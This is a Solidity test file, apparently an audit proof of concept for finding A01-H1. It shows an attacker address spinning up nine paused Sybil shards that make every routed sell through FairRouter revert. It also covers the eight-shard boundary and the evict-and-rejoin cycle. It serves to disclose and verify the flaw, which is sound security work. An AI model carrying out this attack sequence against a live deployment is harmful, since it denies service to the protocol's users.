// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// AUDIT-01 proof of concept for finding A01-H1. Audit evidence only: it lives outside `test/` so that it is not part of
// the project's suite. Run from the repository root (separate build directories, so `out/` and `cache/` are untouched):
//
//   FOUNDRY_TEST=docs/audit/poc FOUNDRY_OUT=cache/audit01-out FOUNDRY_CACHE_PATH=cache/audit01-cache \
//     forge test --match-path 'docs/audit/poc/*' -vv
//
// It uses the project's own RC2 harness (real PoolManager, ShardFactory, RuleXShard clones, FairRouter, FairShardHook).

import {RuleXShard} from "../../../src/rc/RuleXShard.sol";
import {FairShardHook} from "../../../src/rc2/FairShardHook.sol";
import {Rc2Base} from "../../../test/rc2/Rc2Base.sol";

/// @notice A curator who owns more than `FairRouter.MAX_PARKS` (8) minimum-weight shards can make every routed sell of
///         every registered hook revert `Fragmented`: shards are created permissionlessly, `join` is permissionless,
///         and the curator can drop a member's weight to zero at any time with `setPaused(true)`. A member found below
///         `minWeight` is only made dormant when the route closes successfully, so when the ninth park ends the route
///         and the hook reverts, the dormancy is rolled back and the next sell meets the same members again.
contract Audit01RouterParkDoS is Rc2Base {
    uint256 internal constant L = 10_000e6;
    address internal constant ATTACKER = address(0xBAD);

    RuleXShard internal honest;
    RuleXShard[] internal sybils;

    function setUp() public {
        _setUpRc2();
        _addFairHook(8, 12, madapter, 0); // the deployed LIVE-02 hook A limits: 8 legs, 12 visits
        honest = RuleXShard(factory.createShard(32, true, 0));
        _addLp(honest, L, 0);
        _addLp(honest, L, 0); // capacity 18,000 USDC
    }

    function _sybils(uint256 n) internal {
        for (uint256 i; i < n; ++i) {
            vm.prank(ATTACKER);
            RuleXShard s = RuleXShard(factory.createShard(1, true, 0));
            _addLp(s, 1112e6, 0); // smallest deposit with capacity >= minWeight (0.9 x 1,112 = 1,000.8 USDC)
            sybils.push(s);
        }
        vm.warp(vm.getBlockTimestamp() + 13);
        _setFeeds(3000e8);
        for (uint256 i; i < n; ++i) {
            frouter.join(address(sybils[i]));
        }
    }

    function _pauseAll(bool p) internal {
        for (uint256 i; i < sybils.length; ++i) {
            vm.prank(ATTACKER);
            sybils[i].setPaused(p);
        }
    }

    function _sell(uint256 q) internal returns (bool ok, bytes memory ret) {
        (uint256 aIn,) = _aInFor(0, q);
        (ok, ret) = _call(_fairSellCall(0, aIn));
    }

    /// @notice Nine paused Sybil shards at the minimum pass block all routed sells, persistently.
    function test_ninePausedShardsBlockEveryRoutedSell() public {
        frouter.join(address(honest)); // position 1: wins ties at pass 0
        _sybils(9);
        _pauseAll(true);

        // First sell: the honest shard (pass 0, lowest position) funds it whole; its pass rises above the Sybils'.
        (bool ok,) = _sell(3000e6);
        assertTrue(ok, "first sell served by the honest shard");
        assertGt(frouter.passOf(address(honest)), 0);

        // Every later sell meets the nine paused Sybils first (pass 0 < honest pass) and reverts after the 9th park.
        uint256 n0 = fhooks[0].nonce();
        for (uint256 round; round < 3; ++round) {
            bytes memory ret;
            (ok, ret) = _sell(3000e6);
            assertFalse(ok, "sell blocked");
            assertTrue(_contains(ret, FairShardHook.Fragmented.selector), "Fragmented(0, q)");
        }
        assertEq(fhooks[0].nonce(), n0, "no quote was created");
        for (uint256 i; i < 9; ++i) {
            assertTrue(frouter.isActive(address(sybils[i])), "park rolled back: Sybil still active");
        }
        assertGt(honest.fundable(), 3000e6, "the honest shard still had ample capacity");
    }

    /// @notice With eight paused Sybils (= MAX_PARKS) the sell succeeds and the parks persist as dormancy: the attack
    ///         needs at least nine shards. Cost to the attacker: 9 x 1,112 USDC of its own capital, which it keeps.
    function test_eightPausedShardsAreParkedAndSellSucceeds() public {
        frouter.join(address(honest));
        _sybils(8);
        _pauseAll(true);
        (bool ok,) = _sell(3000e6);
        assertTrue(ok);
        (ok,) = _sell(3000e6);
        assertTrue(ok, "8 parks fit; the honest shard funds the quote");
        for (uint256 i; i < 8; ++i) {
            assertFalse(frouter.isActive(address(sybils[i])), "parked members became dormant");
        }
    }

    /// @notice The permissionless remedy is `evict` (one transaction per Sybil). The attacker restores the block with
    ///         `setPaused(false)` + `join` + `setPaused(true)` per shard; `join` places it at V, again at the minimum.
    function test_evictionRestoresServiceUntilTheAttackerRejoins() public {
        frouter.join(address(honest));
        _sybils(9);
        _pauseAll(true);
        (bool ok,) = _sell(3000e6);
        assertTrue(ok);
        (ok,) = _sell(3000e6);
        assertFalse(ok, "blocked");

        for (uint256 i; i < 9; ++i) {
            frouter.evict(address(sybils[i])); // anyone
        }
        (ok,) = _sell(3000e6);
        assertTrue(ok, "service restored after nine evictions");
        (ok,) = _sell(3000e6);
        assertTrue(ok);

        _pauseAll(false);
        for (uint256 i; i < 9; ++i) {
            frouter.join(address(sybils[i]));
        }
        _pauseAll(true);
        // The honest shard was charged since; the rejoined Sybils sit at V, at or below its pass.
        (ok,) = _sell(3000e6);
        if (ok) (ok,) = _sell(3000e6); // at most one sell is served while the honest shard is at V itself
        assertFalse(ok, "blocked again after the attacker rejoins");
    }
}
